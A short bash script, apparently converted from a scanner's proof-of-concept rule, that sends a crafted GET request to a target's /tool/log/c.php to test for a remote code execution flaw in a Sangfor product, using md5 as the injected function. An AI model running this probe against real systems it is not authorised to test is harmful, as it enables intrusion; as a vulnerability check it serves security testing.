#!/bin/bash
# Converted from pocs\sangfor-ba-rce.yml

r1="randomLowercase(8)"

echo "Using ./bin/httpie.exe to run rule r0..."
./bin/httpie.exe GET "$1/tool/log/c.php?strip_slashes=md5&host=$r1"
